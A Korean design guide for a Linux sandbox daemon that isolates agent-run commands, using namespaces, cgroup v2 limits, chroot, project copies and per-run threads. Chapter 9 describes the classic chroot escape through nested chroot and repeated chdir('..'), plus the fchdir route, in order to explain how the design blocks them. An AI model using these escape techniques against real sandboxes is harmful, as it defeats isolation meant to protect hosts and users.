| `CLONE_NEWCGROUP` | cgroup | cgroup 경로 보기 | 자기 cgroup이 루트처럼 보임 |
| `CLONE_NEWUSER` | user | uid 대응 | sbx는 쓰지 않고 차단함 |

`/proc/self/ns/`에는 `time`도 있지만 sbx는 쓰지 않음.

`spike.c`에서 cgroup namespace만 `clone`이 아니라 뒤늦게 `unshare(CLONE_NEWCGROUP)`로 만듦. **`unshare`** 는 새 프로세스를 만들지 않고 현재 프로세스가 새 namespace로 옮겨 가는 호출임. 부모가 자식을 cgroup에 넣은 뒤에 해야 그 cgroup이 루트로 보이기 때문임.

### PID namespace: 한 프로세스에 번호가 둘

새 PID 표의 첫 프로세스는 번호 1을 받음. 그런데 부모 표에서도 번호를 하나 받음.

```text
바깥 PID 표                 샌드박스 PID 표
  48213  ───────────────▶     1        (예시)
  48214  ───────────────▶     2
```

같은 `task_struct` 하나에 번호가 두 개 붙음. `/proc/<pid>/status`의 **NSpid** 줄이 이것을 보여 줌. 일반 프로세스는 하나(`NSpid: 23348`)이고, 샌드박스 프로세스는 바깥에서 볼 때 `48213 1`처럼 둘로 나옴.

그래서 "자식은 자기가 PID 1이라고 믿고, 바깥 sbxd는 48213으로 관리함"이 동시에 성립함.

### mount namespace: 복사로 시작

새 마운트 표는 빈 표가 아니라 **복사본**임(4장 [마운트 표는 누가 가지는가](#마운트-표는-누가-가지는가)). 복사되는 것은 표뿐이고 파일은 공유됨. 그래서 `CLONE_NEWNS`만으로는 `ls /` 결과가 그대로임. 조립 과정 페이지의 2단계가 이 상태임. 3단계에서 새 트리를 만들어도 `ls /`가 그대로인 이유는 프로세스의 `/`가 아직 옛 뿌리이기 때문임. 루트를 교체하는 단계(축소판은 `chroot`)에서 비로소 바뀜(9장).

### network namespace: 비어서 안전함

새 네트워크 namespace에는 외부 인터페이스가 없고, 꺼진 `lo`(loopback, 자기 자신과 통신하는 가상 장치)만 있음. 프로토타입 실제 출력임.

```text
ifaces ['lo']
net blocked: [Errno 101] Network is unreachable
loopback ok
```

`spike.c` 후반의 `ioctl(s, SIOCSIFFLAGS, &r)`이 `lo`를 켬. `ioctl`은 termios 쪽에서 본 "장치 설정용 만능 시스템 콜"임. 프로그램이 `127.0.0.1`을 쓰려면 필요함.

명세서가 범위 밖으로 둔 `veth/bridge`는 namespace 안과 밖을 잇는 가상 랜선임. sbx는 일부러 안 이으니 필요가 없음.

### 왜 namespace만으로는 모자라는가

- **보이는 범위만 바꿈.** 메모리는 무제한으로 쓸 수 있음 → cgroup 필요
- **커널은 하나임.** 커널 버그를 이용하면 벗어날 수 있음 → 명세서의 "막지 않는 것"
- **파일은 그대로임.** 마운트 표는 복사본임 → `chroot`와 프로젝트 사본 필요

### 트레이드오프: VM과 비교

| | 샌드박스(namespace) | VM |
|---|---|---|
| 커널 | 공유 | 별도 |
| 시작 시간 | 프로토타입 평균 0.9ms (cgroup 생성, 삭제 제외). 축소판은 여기에 복사 시간이 더해짐 | 운영체제 부팅 시간 |
| 격리 강도 | 약함. 커널 버그에 노출됨 | 강함 |
| 메모리 비용 | 거의 없음 | 운영체제 전체 |

Docker, Kubernetes, bubblewrap, Flatpak이 모두 이 namespace 위에 만들어짐.

---

## 8장. cgroup v2: memory.max의 정체

> 풀리는 말: `memory.max`, `cgroup.procs`, `memory.events`, `oom_kill`, `pids.max`, `cpu.max`, `cgroup.kill`, `memory.oom.group`, `subtree_control`

### 문제

namespace로 안 보이게 해도, 샌드박스 안에서 메모리를 끝없이 쓰면 VM 전체가 스왑에 빠져 멈춤.

### 순진한 해법

`setrlimit`으로 프로세스 한도를 걸면 됨? 프로세스별 한도라 자식 100개가 각각 한도만큼 씀. 에이전트가 실행하는 `make -j`, `pytest` 등은 프로세스를 많이 만듦.

### 핵심 통찰

> **프로세스를 묶음으로 관리하고, 커널이 묶음 전체의 사용량을 합산해 한도와 비교함.**

이 묶음이 **cgroup(control group)** 임. namespace가 "무엇이 보이는가"라면 cgroup은 "얼마나 쓸 수 있는가"임.

### 파일 트리가 곧 인터페이스

cgroup은 시스템 콜이 아니라 2장의 가상 파일 시스템으로 다룸. **디렉터리 하나가 cgroup 하나**임. 파일에 쓰면 설정이 됨.

VM 실제 트리임.

```text
/sys/fs/cgroup/                       루트
├─ init.scope/                        systemd(PID 1)
├─ system.slice/                      서비스들
└─ user.slice/
   └─ user-1000.slice/
      └─ session-65.scope/            지금 내 SSH 세션
         ├─ cgroup.procs              여기 속한 PID 목록
         ├─ memory.max
         ├─ memory.current
         └─ ...
```

프로세스는 정확히 하나의 cgroup에 속함. 내 프로세스가 어디 있는지 `/proc/self/cgroup`에 나옴.

```text
0::/user.slice/user-1000.slice/session-65.scope
```

이 디렉터리의 파일 실제 값임.

```text
memory.max        max          ← 한도 없음
memory.current    3645440      ← 현재 약 3.6MB 사용
memory.peak       3899392      ← 최고 사용량
memory.swap.max   max
pids.max          max
pids.current      5
cpu.max           max 100000
memory.events:
  low 0 / high 0 / max 0 / oom 0 / oom_kill 0 / oom_group_kill 0
```

명세서가 말한 **`memory.max`는 이 묶음 전체가 쓸 수 있는 메모리 상한을 바이트로 적는 파일**임. 기본값 `max`는 무제한이고, 512MB로 하려면 `536870912`(512 × 1024 × 1024)를 씀. `/sys/fs/cgroup` 아래에 `mkdir`하면 커널이 이 파일들을 **자동으로 만들어 줌**.

### 동작 원리

프로세스가 페이지 폴트로 새 페이지를 받을 때(6장), 커널은 페이지를 `task_struct`가 가리키는 cgroup에 합산함.

```text
페이지 폴트 → 합계 + 4096 → 한도 이하면 내줌
                         → 한도 초과면
                            1. 묶음의 캐시를 회수
                            2. 그래도 안 되면 묶음 안에서 OOM kill
```

시스템 전체가 아니라 **이 묶음 안에서만** OOM이 일어남. 프로토타입 실제 출력임.

```text
[sbx] reason=OOM code=0 oom_kill=3 peak_kb=65536 wall_ms=31.8
```

64MB 한도에서 최고 사용량이 정확히 65536KB(64 × 1024)이고, 31.8ms 만에 끝남.

### 파일별 설명

| 파일 | 값 | 뜻 |
|---|---|---|
| `memory.max` | `536870912` | 메모리 상한 |
| `memory.swap.max` | `0` | 스왑 사용 금지 (6장) |
| `memory.oom.group` | `1` | OOM 때 묶음 전체를 같이 죽임. 일부만 죽어 이상한 상태로 남는 것을 막음 |
| `memory.events` | 읽기 전용 | 사건 횟수. `oom_kill`은 OOM으로 죽은 프로세스 수 |
| `memory.peak` | 읽기 전용 | 최고 사용량 |
| `pids.max` | `256` | 프로세스 수 상한 |
| `cpu.max` | `100000 100000` | CPU 상한 |
| `cgroup.procs` | PID | 쓰면 그 프로세스가 묶음으로 옮겨짐 |
| `cgroup.kill` | `1` | 쓰면 묶음 전체에 SIGKILL |
| `cgroup.subtree_control` | `+cpu +memory +pids` | 자식 cgroup에서 쓸 기능 활성화 |

**cpu.max** 는 "기간 중 사용 가능 시간"임. 단위는 마이크로초임.

```text
100000 100000 = 100ms마다 100ms 사용 = 코어 1개
 50000 100000 = 100ms마다  50ms 사용 = 코어 0.5개
200000 100000 = 100ms마다 200ms 사용 = 코어 2개
```

명세서의 `--cpu × 100000 100000`이 이 계산임. CPU를 다 쓰면 죽는 게 아니라 다음 기간까지 멈춤.

**pids.max** 를 넘기면 `fork`가 `EAGAIN`으로 실패함. 무한 `fork`(fork bomb)를 막음. 프로토타입 실제 출력은 `fork stopped at 30 [Errno 11]`임. 한도는 32였음.

**cgroup.subtree_control** 이 필요한 이유는 기능을 아래로 내려 주는 방식 때문임. 부모가 켜 줘야 자식 디렉터리에 `memory.max` 같은 파일이 생김. VM 루트는 이미 `cpu memory pids`가 켜져 있음. 또한 cgroup v2에는 "프로세스는 말단에 두고, 중간 노드는 분배만 한다"는 규칙이 있어서 `sbx/` 아래에 실행별 디렉터리를 만드는 구조가 됨.

### 왜 파이프로 동기화하는가

프로세스를 만든 **뒤에** cgroup에 넣으므로 경쟁 상태가 생김.

```text
나쁜 순서:
  clone → 자식이 메모리 대량 할당 → 부모가 cgroup에 넣음 (이미 늦음)

좋은 순서:
  부모                          자식
  pipe 생성
  clone ───────────────────▶   read(sync_r)에서 멈춤
  cgroup.procs에 자식 PID 씀
  close(sync_w) ───────────▶   EOF로 깨어남
                               설정 시작
```

명세서 생성 순서의 "부모가 자식을 cgroup.procs에 넣은 뒤 pipe로 진행 신호를 보낸다"가 이 그림임.

### 정리

실행이 끝나면 cgroup 디렉터리를 `rmdir`함. 안에 프로세스가 남아 있으면 지워지지 않아서, 죽음이 끝나길 기다려 몇 번 재시도함. 기존 프로토타입 `spike.c` 끝의 `for (k < 200 && rmdir(cg))` 반복문이 그것임. 여기서 파일이 들어 있어 보여도 `rmdir`이 되는 이유는 그 파일들이 진짜 파일이 아니기 때문임.

### 트레이드오프

cgroup은 메모리, CPU, 프로세스 수를 강하게 제한하지만 ext4 **디스크 용량**은 제한하지 못함. 그래서 로그와 프로젝트 사본 용량은 별도로 관리해야 함. **[변경]** 기존: overlay 용량.

### 실무

systemd가 모든 서비스를 cgroup으로 묶음. VM의 `system.slice` 트리가 그 결과임. `docker run --memory=512m`, Kubernetes 파드 메모리 제한도 결국 `memory.max`에 값을 쓰는 동작임.

---

## 9장. chroot: 프로세스의 `/`를 교체

> **[변경]** 기존: 9장 pivot_root(마운트 표의 뿌리를 교체). → 지금: `chroot`(프로세스의 루트 포인터만 교체). 기존 가이드에서 "순진한 해법"으로 소개했던 것을 주인공으로 씀. 이유는 설명이 쉽고, 11장의 커널 규칙 덕분에 seccomp 없이도 user namespace를 막을 수 있기 때문임.

> 풀리는 말: "chroot", "새 루트 조립", "읽기 전용으로 다시 마운트", "CAP_SYS_CHROOT"

### 문제

7장의 mount namespace는 마운트 **표의 복사본**을 줄 뿐이라 `ls /` 결과가 그대로임. 호스트의 `/home/kangmin/.ssh`도 그대로 보임. 프로세스가 보는 파일 트리 자체를 바꿔야 함.

### 핵심 통찰

3장의 `task_struct`에서 `fs` 포인터가 가리키는 곳에 **루트 디렉터리**와 **현재 디렉터리**가 있음. 커널은 `/`로 시작하는 경로를 풀 때 이 루트 디렉터리에서 출발함. `chroot(path)`는 이 포인터 하나를 `path`로 바꿈.

```text
chroot 전:  "/etc/passwd"  →  호스트 /  →  etc  →  passwd
chroot 후:  "/etc/passwd"  →  새 루트   →  etc  →  passwd (새 루트 안의 것)
```

새 루트 밖으로 가는 경로는 없음. 새 루트에서 `..`을 풀면 커널이 그 자리에 멈춤. 그래서 새 루트에 넣지 않은 `~/.ssh`는 **경로 자체가 존재하지 않음**(`ENOENT`).

### 동작 순서

자식(새 namespace 안)에서 이렇게 조립함. 오류 검사는 생략한 예시임.

```c
mount(NULL, "/", NULL, MS_REC | MS_PRIVATE, NULL);           // 4장: 전파 끊기
mount("tmpfs", R, "tmpfs", 0, "size=16m");                   // 새 루트 R
mkdir(R "/usr", 0755);
mount("/usr", R "/usr", NULL, MS_BIND, NULL);                // 4장: bind
mount(NULL, R "/usr", NULL,
      MS_REMOUNT | MS_BIND | MS_RDONLY | MS_NOSUID, NULL);   // 읽기 전용, setuid 무시
symlink("usr/bin", R "/bin");                                // /bin → /usr/bin
symlink("usr/lib", R "/lib");
/* /etc/passwd, /etc/group, /etc/ld.so.cache: 빈 파일을 만들고 파일 하나씩 bind */
mount(copy_dir, R "/work", NULL, MS_BIND, NULL);             // 10장: 프로젝트 사본
mount("tmpfs", R "/tmp", "tmpfs", 0, "size=64m");
/* /dev/null, zero, random, urandom: 빈 파일을 만들고 호스트 장치를 bind */
mount("proc", R "/proc", "proc", 0, NULL);                   // 7장: 새 PID namespace의 /proc
mount(NULL, R, NULL, MS_REMOUNT | MS_RDONLY, NULL);           // 새 루트 자체를 읽기 전용으로
chroot(R);
chdir("/work");
```

마지막 두 줄이 핵심임. `chroot`는 현재 디렉터리를 바꾸지 않음. `chdir`를 빼먹으면 현재 디렉터리가 새 루트 **밖**에 남고, 상대 경로 `../../`로 호스트 파일에 닿을 수 있음.

### pivot_root와 비교

| | `chroot` (축소판) | `pivot_root` (기존) |
|---|---|---|
| 바꾸는 것 | 프로세스의 루트 포인터 | mount namespace의 뿌리 |
| 옛 루트 | 마운트 표에 남음. 경로로는 못 감 | `umount2(MNT_DETACH)`로 떼어 낼 수 있음 |
| 조건 | `CAP_SYS_CHROOT`만 있으면 됨 | 새 루트가 마운트 지점, 전파 private 등 조건이 많음 |
| 수업 | 수업 밖. 함수 하나라 설명이 짧음 | 수업 밖. glibc 함수가 없어 `syscall()`로 부름 |
| user namespace | chroot 상태면 커널이 생성을 거부(11장) | 거부하지 않아 seccomp이 필요했음 |
| 벗어나기 | `CAP_SYS_CHROOT`가 있으면 가능 | 옛 루트를 떼면 경로가 없음 |

### chroot 탈출과 막는 법

유명한 탈출법이 있음. root 프로세스가 안에서 `mkdir x; chroot x`를 하면 현재 디렉터리가 새 루트 밖에 놓이고, `chdir("..")`를 반복하면 진짜 `/`에 닿음. 이것이 chroot가 "보안 장치가 아니다"라는 말의 근거임.

축소판은 세 가지로 막음.

1. **실제 명령은 root가 아님.** 손자가 uid를 내리면 커널이 capability를 지우므로(5장) `chroot` 자체가 `EPERM`임.
2. **root로 돌아갈 수 없음.** `no_new_privs`와 `/usr`의 `MS_NOSUID`가 setuid 프로그램을 막음(5장).
3. **밖을 가리키는 fd가 없음.** 열린 디렉터리 fd가 있으면 `fchdir`로 밖에 나갈 수 있음. 그래서 자식은 시작하자마자 필요한 pipe를 뺀 fd를 모두 닫음(13장).

PID 1은 root로 남지만 사용자 명령을 받지 않고 `waitpid`만 하므로 공격 대상이 되지 않음. 실제 명령과 uid가 달라 `kill`이나 `ptrace`도 닿지 않음.

### 트레이드오프

`chroot`는 `pivot_root`보다 단순하지만, 루트 권한을 가진 프로세스에게는 벽이 아님. 축소판의 안전은 **"chroot + 권한 없는 uid"의 조합**에서 나옴. 둘 중 하나만으로는 부족함.

---

## 10장. 프로젝트 사본과 순회 비교: 파일 변경을 가두기

> **[변경]** 기존: 10장 overlayfs(원본 위에 투명 필름을 겹치고, whiteout과 opaque 속성으로 변경 판정). → 지금: 실행 전에 프로젝트를 복사하고, 실행 후 사본을 순회해 기준 목록과 비교함. 수업의 `cp`(ch02)와 `ls -R`(ch03)을 합친 것임.

> 풀리는 말: "사본", "base.lst", "D·M·A", "apply 충돌", "rename으로 반영"

### 문제

에이전트는 빌드하고 파일을 고쳐야 하므로 `/work`에 쓸 수 있어야 함. 그러면서 `rm -rf`가 원본을 지우면 안 됨.

### 순진한 해법

**원본을 읽기 전용으로 bind.** 안전하지만 `make`조차 실패함. 쓰기를 허용하면서 원본을 지키는 방법이 필요함.

### 핵심 통찰

> **원본에서 실행하지 말고 사본에서 실행함. 끝나면 사본이 어떻게 달라졌는지 보고, 사람이 고른 것만 원본에 옮김.**

```text
실행 전:  원본 ──복사──▶ runs/a3f2/work/      + base.lst (복사 직후 목록)
실행 중:  샌드박스 /work = runs/a3f2/work/ (bind)
실행 후:  runs/a3f2/work/ 순회 ──비교── base.lst  →  D, M, A 목록
apply:    목록의 파일만 원본에 반영
discard:  runs/a3f2/ 삭제
```

### 복사: 수업의 cp를 재귀로

```c
void copy_tree(const char *src, const char *dst) {
    DIR *d = opendir(src);                     // ch03 ls
    struct dirent *e;
    while ((e = readdir(d)) != NULL) {
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        /* s = src/이름, t = dst/이름 */
        struct stat st;
        lstat(s, &st);                         // 링크를 따라가지 않음
        if (S_ISDIR(st.st_mode))      { mkdir(t, st.st_mode & 0777); copy_tree(s, t); }
        else if (S_ISREG(st.st_mode)) copy_file(s, t);     // ch02 cp: read/write 반복
        else if (S_ISLNK(st.st_mode)) { readlink(s, buf, sizeof buf); symlink(buf, t); }
        /* FIFO, 장치 파일은 건너뜀 */
        add_base(rel, &st);                    // base.lst에 한 줄
    }
    closedir(d);
}
```

`stat`이 아니라 `lstat`을 쓰는 이유: `stat`은 심볼릭 링크를 따라가서 링크가 가리키는 파일의 정보를 줌. 프로젝트 안에 `secret -> /etc/shadow` 링크가 있으면 링크 너머를 읽게 됨. `lstat`은 링크 자체의 정보를 줌. 구조체는 `stat`과 같음. `lstat`은 수업에 나오지 않아 명세서의 수업 밖 목록에 있음.

**복사는 uid를 등록 사용자로 낮춘 자식이 함.** 데몬은 root라 아무 파일이나 읽을 수 있음. 링크 처리에 실수가 있어도, 사용자 권한이면 사용자가 원래 못 읽는 파일은 복사되지 않음. 13장의 "대리인 혼동"을 막는 두 번째 벽임.

### base.lst: 기준 목록

복사 직후 사본과 원본의 상태를 한 줄씩 적음. (예시)

```text
F 1532 1730345678.123456789 1730300000.000000000 src/main.c
D 0    1730345678.120000000 1730300000.000000000 src
L 11   1730345678.125000000 1730300000.000000000 secret
```

종류, 크기, 사본의 수정 시각, 원본의 수정 시각, 경로 순서임. 수정 시각은 `st_mtim`(나노초)을 씀.

### 판정: 두 목록 비교

실행 후 사본을 같은 방식으로 다시 순회해 지금 목록을 만들고 `base.lst`와 비교함.

| 상태 | 판정 |
|---|---|
| base에 있고 지금 없음 | `D` 삭제 |
| base에 없고 지금 있음 | `A` 추가 |
| 둘 다 있고 크기나 수정 시각이 다름 | `M` 수정 |
| 둘 다 있고 같음 | 변경 없음 |

내용은 비교하지 않음. 같은 내용을 다시 써도 수정 시각이 바뀌므로 `M`으로 나옴. 실제로 쓰기가 있었으니 틀린 판정은 아님.

> **[변경]** 기존 overlay 방식에는 "디렉터리 교체(opaque)" 판정이 있었음. 지금은 디렉터리를 지우고 새로 만들면 안의 파일이 하나씩 `D`와 `A`로 나옴.

### apply: 원본에 반영

규칙은 넷임.

1. **실행이 끝난 뒤에만** 함. 실행 중에는 사본이 계속 바뀜.
2. **uid를 낮춘 자식이** 함. 등록 사용자가 못 쓰는 곳에는 반영되지 않음.
3. **임시 파일 + `rename`.** `src/.main.c.sbx-tmp`에 다 쓴 뒤 `rename`으로 `src/main.c`를 바꿈. `rename`은 같은 파일 시스템 안에서 한 번에 바뀌므로, 중간에 죽어도 반쯤 쓴 파일이 남지 않음. 임시 파일을 대상과 **같은 디렉터리**에 두는 이유가 이것임. 다른 파일 시스템이면 `EXDEV`로 실패함.
4. **[보완] 충돌 검사.** 실행 도중 사람이 원본을 고쳤을 수 있음. 원본의 지금 크기·수정 시각이 base의 원본 값과 다르면 그 파일은 반영하지 않고 충돌로 알림.

삭제(`D`)는 `unlink`, 빈 디렉터리는 `rmdir`, 추가 디렉터리는 `mkdir`로 반영함. `.git`도 일반 파일처럼 복사되고 비교됨. 그래서 샌드박스에서 `git commit`한 결과도 검토 후 반영할 수 있음.

### overlayfs와 비교

| | 사본 (축소판) | overlayfs (기존) |
|---|---|---|
| 시작 비용 | 프로젝트 크기에 비례 | 거의 없음 (프로토타입 0.9ms) |
| 디스크 | 프로젝트 크기만큼 더 씀 | 바뀐 파일만 |
| 판정 | 두 목록 비교 | upper의 whiteout·xattr 해석 |
| 수업 | ch02 cp, ch03 ls | 수업 밖 |
| 실행 중 원본 수정 | 사본과 무관, apply 때 충돌 검사 | 동작이 정의되지 않음 |

### 트레이드오프

설명은 쉬워졌고 비용은 커짐. VM 디스크 여유가 1.4GB이므로 `--max-copy`(기본 100MB)로 복사 크기를 막고, 데모 프로젝트는 1MB 이하로 잡음. 사본에 쓰는 양은 ext4라 cgroup이 막지 못함(6장). 이것은 기존 설계의 "upper 용량" 문제와 같고, 리스크로 남아 있음.

---

## 11장. seccomp 없이 무엇이 막는가

> **[변경]** 기존: 11장 seccomp BPF(BPF 필터로 `mount`, `ptrace`, `CLONE_NEWUSER` 등을 `EPERM`으로 차단). → 지금: seccomp을 빼고, 권한 없는 uid와 커널의 chroot 규칙이 그 일을 대신함.

> 풀리는 말: "권한 부족으로 실패", "chroot 상태의 CLONE_NEWUSER", "T8c"

### 문제

seccomp은 "이 시스템 콜은 부르지 마"를 커널에 등록하는 장치였음. 이것을 빼면 샌드박스 안의 명령이 `mount`, `unshare`, `ptrace`를 부를 수 있음. 부를 수는 있지만 **성공하는가**는 다른 문제임.

### 핵심 통찰

> **대부분의 위험한 시스템 콜은 capability가 있어야 성공함. 실제 명령은 capability가 없는 uid로 돌므로 커널이 이미 거부함.**

5장에서 본 대로 uid가 0에서 다른 값으로 바뀌면 커널이 capability를 모두 지움. 그래서 이렇게 됨.

| 시도 | 필요한 capability | 결과 |
|---|---|---|
| `mount`, `umount2` | `CAP_SYS_ADMIN` | `EPERM` |
| `chroot` (탈출 시도) | `CAP_SYS_CHROOT` | `EPERM` |
| `unshare(CLONE_NEWNS)` 등 user가 아닌 namespace | `CAP_SYS_ADMIN` | `EPERM` |
| PID 1에 `ptrace`, `kill` | 같은 uid 또는 `CAP_SYS_PTRACE`·`CAP_KILL` | `EPERM` |
| setuid 프로그램(`sudo`) | 해당 없음 | `no_new_privs`, `MS_NOSUID`로 root가 안 됨 |

### 예외: user namespace

user namespace는 다름. 만드는 데 capability가 필요 없고, 만들면 **그 안에서 모든 capability를 얻음**. 그 안에서 `chroot`를 다시 부를 수 있으니, 9장의 탈출법이 되살아날 수 있음. 기존 프로토타입에서 필터 없이는 권한을 내린 명령도 user namespace를 만들 수 있었던 것이 이 위험임.

**[보완]** 커널에는 이것을 막는 규칙이 있음. `clone(2)` man page는 `CLONE_NEWUSER`의 `EPERM` 이유로 "호출자가 chroot 환경에 있다(루트 디렉터리가 자기 mount namespace의 루트와 다르다)"를 적음. Linux 3.9부터임. 위 탈출을 막으려고 넣은 규칙임.

```text
pivot_root 후:  프로세스 루트 == namespace 루트  →  chroot 상태 아님  →  user namespace 생성 가능
chroot 후:      프로세스 루트 != namespace 루트  →  chroot 상태       →  EPERM
```

기존 설계가 seccomp으로 `CLONE_NEWUSER`를 막아야 했던 이유와, 축소판이 막지 않아도 되는 이유가 이 그림 하나에 있음.

**다만 VM에서 아직 확인하지 않았음.** 명세서의 T8c가 이것을 확인함.

```sh
sbx run -- unshare -U true      # EPERM으로 실패해야 함
sbx run -- unshare -Ur true     # EPERM으로 실패해야 함
```

실패하지 않으면 설계를 다시 봄. 명세서 리스크의 대응은 `pivot_root`로 되돌리고 seccomp 규칙 하나(`CLONE_NEWUSER`)만 다시 넣는 것임.

### 남는 위험

일반 사용자도 부를 수 있는 시스템 콜에 커널 버그가 있으면 막지 못함. seccomp은 부를 수 있는 시스템 콜 수를 줄여 이 위험을 줄였음. 축소판은 이 방어가 없으므로 발표에서 **보안 제품이 아니라 실수를 막는 격리**라고 밝힘.

---

## 12장. 스레드로 감시하기: read, waitpid, 관리 스레드

> **[변경]** 기존: 12장 epoll, timerfd, pidfd(스레드 하나가 모든 사건을 fd로 바꿔 `epoll_wait` 한 곳에서 기다림). → 지금: 기다릴 것마다 스레드를 하나 두고, 각 스레드는 수업에서 배운 블로킹 호출 하나에서 멈춤.

> 풀리는 말: "실행 스레드", "관리 스레드", "100ms마다", "EOF 뒤 waitpid", "플래그만 세운다"

### 문제

데몬은 동시에 여러 사건을 기다려야 함.

- 새 클라이언트 연결
- 연결마다 들어오는 요청
- 실행마다 나오는 출력
- 실행마다의 종료
- 실행마다의 마감 시각

### 순진한 해법

스레드 하나에서 차례로 부르면 첫 `read`에서 멈춤. 실행 A의 출력을 기다리는 동안 새 연결도, 실행 B의 종료도 처리하지 못함. `read`, `accept`, `waitpid`는 **사건이 올 때까지 멈추는(blocking)** 호출이기 때문임.

### 핵심 통찰

> **블로킹 호출은 기다릴 것이 하나일 때는 문제가 없음. 그러니 기다릴 것마다 스레드를 하나씩 둠.**

기존 설계는 반대로 갔음. 사건을 전부 fd로 바꿔(`timerfd`, `pidfd`) `epoll` 하나로 기다렸음. 효율적이지만 세 호출 모두 수업 밖임.

| 기다릴 것 | 기존 | 축소판 | 수업 |
|---|---|---|---|
| 새 연결 | epoll + `accept` | main 스레드가 `accept`에서 멈춤 | ch11, ch12 |
| 요청 | epoll + `read` | 연결 스레드가 `read`에서 멈춤 | ch02 |
| 출력 | epoll + `read` | 실행 스레드가 pipe `read`에서 멈춤 | ch10 |
| 종료 | `pidfd` | 실행 스레드가 EOF 뒤 `waitpid` | ch08, ch12 |
| 마감 시각 | `timerfd` | 관리 스레드가 100ms마다 확인 | ch14 `usleep` |

### 실행 스레드: EOF 뒤 waitpid

```c
/* run 요청을 받은 연결 스레드가 그대로 실행 스레드가 됨 */
while ((n = read(out_r, buf, sizeof buf)) > 0) {   // ch10 pipe
    write(log_fd, buf, n);                         // out.log
    write(client_fd, buf, n);                      // 끊겼으면 EPIPE, 무시하고 계속
}
/* n == 0: EOF. 출력 pipe의 쓰기 끝을 가진 프로세스가 모두 사라짐 */
waitpid(pid1, &status, 0);                         // PID 1 회수
judge(run, status);                                // 종료 이유 판정
```

EOF가 오는 때는 2장의 "파이프의 EOF로 신호 보내기"와 같음. 실제 명령이 끝나면 PID 1이 바로 종료하고(3장), PID 1이 사라지면 커널이 그 PID namespace의 나머지를 모두 죽임. 그러면 쓰기 끝이 모두 닫혀 EOF가 옴.

**[보완]** 여기에 함정이 하나 있음. 데몬은 멀티스레드라서, 실행 B의 자식을 `clone`하는 순간 실행 A의 pipe 쓰기 끝이 B의 자식에게도 복사될 수 있음. 그러면 A의 명령이 끝나도 B가 끝날 때까지 A의 EOF가 오지 않음. 그래서 자식은 시작하자마자 자기 pipe를 뺀 fd를 모두 닫음. 명세서의 "동시 실행" 테스트가 이것을 확인함.

### 관리 스레드: 시간 제한과 자원 수집

```c
while (!stop_flag) {
    usleep(100000);                                  // 100ms
    pthread_mutex_lock(&table_lock);
    for (each running r) {
        if (now_ms() >= r->deadline_ms && !r->timed_out) {
            r->timed_out = 1;
            write_file(r->cg, "cgroup.kill", "1");   // 8장: 묶음 전체를 죽임
        }
        r->mem_now = read_num(r->cg, "memory.current");
    }
    pthread_mutex_unlock(&table_lock);
}
```

100ms마다 보므로 `TIMEOUT`은 한도보다 최대 0.1초쯤 늦음. 2초 한도면 2.1초 안팎에서 끝남. 프로토타입의 `timerfd`는 2006.4ms였음.

**왜 `setitimer`나 `alarm`이 아닌가.** 둘 다 수업(ch07)에 나오지만, 타이머가 **프로세스당 하나**이고 만료되면 `SIGALRM`이 프로세스에 옴. 실행 8개가 각자 다른 마감 시각을 가지면 어차피 "가장 가까운 마감" 목록을 직접 관리해야 함. 100ms 확인이 더 단순함.

**왜 `select`가 아닌가.** 수업 코드 ch15에는 있지만 2024년 슬라이드에는 없음. 진도에서 안 나올 수 있어 기대지 않음.

### 종료 이유 판정

판정 순서는 기존과 같음. 바뀐 것은 근거를 어디서 얻느냐뿐임.

| 순서 | 이유 | 근거 |
|---|---|---|
| 1 | `SETUP_FAILED` | PID 1이 준비 단계 전용 종료 코드로 끝남 |
| 2 | `STOPPED` | `stop` 요청 때 연결 스레드가 세운 플래그 |
| 3 | `TIMEOUT` | 관리 스레드가 세운 `timed_out` 플래그 |
| 4 | `OOM` | `memory.events`의 `oom_kill`이 1 이상 |
| 5 | `SIGNAL` | `WIFSIGNALED(status)` |
| 6 | `EXIT` | `WEXITSTATUS(status)` |

플래그는 mutex를 잡고 쓰고 읽음. 시간 초과와 정상 종료가 거의 동시에 일어나도 순서표가 답을 정함.

### 시그널: 플래그만 세움

멀티스레드 프로그램에서 시그널은 아무 스레드에나 배달될 수 있음. 그래서 핸들러에서 일을 하지 않음.

```c
static volatile sig_atomic_t stop_flag = 0;
static void on_term(int sig) { stop_flag = 1; }      // 핸들러는 이것만

struct sigaction sa = { .sa_handler = on_term };     // ch07
sigaction(SIGTERM, &sa, NULL);
sigaction(SIGINT,  &sa, NULL);
signal(SIGPIPE, SIG_IGN);                            // 끊긴 클라이언트에 write해도 죽지 않음
```

관리 스레드가 `stop_flag`를 보고 모든 실행에 `cgroup.kill`을 쓴 뒤, 듣기 소켓을 `shutdown`해 main의 `accept`를 깨움.

### 트레이드오프

| | 스레드 (축소판) | epoll (기존) |
|---|---|---|
| 스레드 수 | 연결 수 + 실행 수 + 3 | 이벤트 루프 1 + 보조 |
| 코드 읽기 | 스레드마다 위에서 아래로 읽힘 | 사건 종류별 분기 |
| 공유 상태 | 실행 테이블을 mutex로 보호해야 함 | 대부분 한 스레드 안 |
| 시간 정확도 | 100ms 단위 | 밀리초 단위 |
| 수업 | ch02, ch08, ch10, ch12, ch14 | 수업 밖 |

동시 실행 상한을 8개로 두면 스레드는 20개 안팎임. 팀 VM에서 문제가 되는 수가 아님.

---

## 13장. 데몬, 소켓, 스레드: sbx 전체 구조

> **[변경]** 기존: 13장 데몬, 소켓, 스레드, mmap. `SO_PEERCRED`로 요청자 uid 확인, 소켓 0660 그룹 `sbx`, TUI 로그 뷰어는 `mmap`. → 지금: 등록 사용자 한 명만 쓰는 소켓(0600), `SO_PEERCRED`와 `mmap` 삭제.

> 풀리는 말: "sbxd", "등록 사용자", "소켓 0600", "유닉스 도메인 소켓", "줄 단위 JSON", "O_APPEND", "감사 로그"

### 왜 프로그램이 둘인가

mount에는 root가 필요함. 그런데 `sbx` 명령을 root로 실행하게 하면 TUI 버그까지 root 위험이 됨. 그래서 권한이 필요한 일을 한 프로그램에 모음.

```text
등록 사용자 영역                        root 영역
 sbx (CLI)  ──┐
              ├─ /run/sbx/sbxd.sock ─▶ sbxd ─ clone ─▶ 샌드박스
 sbx top (TUI)┘     (0600)              │
                                        └ 감사 로그
```

**데몬(daemon)** 은 터미널 없이 백그라운드에서 계속 도는 서비스 프로그램임. 이름 끝의 d가 관습임(`sshd`, `systemd`). 그래서 TUI가 죽어도 샌드박스는 계속 돔.

### 유닉스 도메인 소켓

